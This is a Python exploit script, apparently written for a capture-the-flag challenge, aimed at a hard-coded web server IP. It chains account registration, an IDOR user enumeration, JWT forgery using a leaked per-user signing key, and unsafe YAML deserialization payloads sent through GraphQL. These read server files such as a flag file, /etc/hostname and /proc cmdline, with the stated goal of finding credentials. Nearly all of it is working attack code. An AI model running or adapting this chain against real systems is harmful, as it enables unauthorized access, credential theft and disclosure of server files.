#!/usr/bin/env python3
"""Get file read via YamalBio to find OVERCLOCK credentials — fixed version."""
import requests
import base64
import hashlib
import hmac
import json
import secrets

TARGET = "http://54.151.159.120:8000"
s = requests.Session()

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def b64url_json(data: dict) -> str:
    return b64url(json.dumps(data, separators=(",", ":")).encode())

def forge_jwt(user: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"user_id": user["id"], "name": user["name"], "sign_key": user["sign_key"]}
    signing_input = f"{b64url_json(header)}.{b64url_json(payload)}"
    sig = hmac.new(user["sign_key"].encode(), signing_input.encode(), hashlib.sha256).digest()
    return signing_input + "." + b64url(sig)

# Step 1: Register & login  
username = "p" + secrets.token_hex(4)
password = "P" + secrets.token_hex(8)
r = s.post(f"{TARGET}/api/signup", json={"name": username, "password": password}, timeout=10)
r.raise_for_status()
print(f"[+] Registered: {username}")

r = s.post(f"{TARGET}/api/login", json={"name": username, "password": password}, timeout=10)
token = r.json()["token"]

# Step 2: IDOR
headers = {"Authorization": f"Bearer {token}"}
scout = None
for uid in range(1, 10):
    r = s.get(f"{TARGET}/api/users/{uid}", headers=headers, timeout=10)
    if r.status_code != 200: break
    u = r.json()
    if u.get("can_edit_yaml_bio"):
        scout = u
        break

# Step 3: Forge JWT
forged = forge_jwt(scout)
print(f"[+] Forged scout JWT for {scout['name']}")

fh = {"Authorization": f"Bearer {forged}", "Content-Type": "application/json"}

def read_file_simple(filepath):
    """Simpler approach: put file content as YAML value directly."""
    yaml = f"data: !<tag:yaml.org,2002:python/object/apply:builtins.open> [\"{filepath}\", r]"
    
    r = s.post(f"{TARGET}/graphql", headers=fh,
              json={"query": 'mutation S($p: String!) { submitBio(payload: $p) { id status message } }',
                     "variables": {"p": yaml}}, timeout=15)
    sid = r.json()["data"]["submitBio"]["id"]
    
    r = s.post(f"{TARGET}/graphql", headers=fh,
              json={"query": f'mutation {{ commitBio(submissionId: {sid}) {{ status message }} }}'}, timeout=15)
    commit_res = r.json()
    
    # Read playerBio
    r = s.post(f"{TARGET}/graphql", headers=fh,
              json={"query": "{ playerBio { personalInfo } }"}, timeout=15)
    bio_data = r.json()
    pi = bio_data.get("data", {}).get("playerBio", {}).get("personalInfo", {})
    return commit_res, pi

def read_file_iter(filepath):
    """Read all lines using iterator."""
    yaml = f"lines: !<tag:yaml.org,2002:python/object/apply:builtins.list> [!<tag:yaml.org,2002:python/object/apply:builtins.open> [\"{filepath}\", r]]"
    
    r = s.post(f"{TARGET}/graphql", headers=fh,
              json={"query": 'mutation S($p: String!) { submitBio(payload: $p) { id status message } }',
                     "variables": {"p": yaml}}, timeout=15)
    sid = r.json()["data"]["submitBio"]["id"]
    
    r = s.post(f"{TARGET}/graphql", headers=fh,
              json={"query": f'mutation {{ commitBio(submissionId: {sid}) {{ status message }} }}'}, timeout=15)
    commit_res = r.json()
    
    r = s.post(f"{TARGET}/graphql", headers=fh,
              json={"query": "{ playerBio { personalInfo } }"}, timeout=15)
    pi = r.json().get("data", {}).get("playerBio", {}).get("personalInfo", {})
    return commit_res, pi

# First, let's verify by reading the known flag file
print("\n--- Test: read /F L A G .md ---")
commit_res, pi = read_file_iter("/F L A G .md")
print(f"Commit: {commit_res}")
print(f"personalInfo: {json.dumps(pi, indent=2)[:500]}")

# Now read critical files
files = [
    "/etc/hostname",
    "/proc/1/cmdline", 
    "/proc/self/cmdline",
]

for f in files:
    print(f"\n--- {f} ---")
    try:
        commit_res, pi = read_file_iter(f)
        commit_status = commit_res.get("data", {}).get("commitBio", {}).get("status", "?")
        commit_msg = commit_res.get("data", {}).get("commitBio", {}).get("message", "")
        
        if commit_status == "committed":
            lines = pi.get("lines", [])
            print(f"Lines: {lines}")
        else:
            print(f"Failed: {commit_status} - {commit_msg}")
    except Exception as e:
        print(f"Error: {e}")

print("\n=== DONE ===")
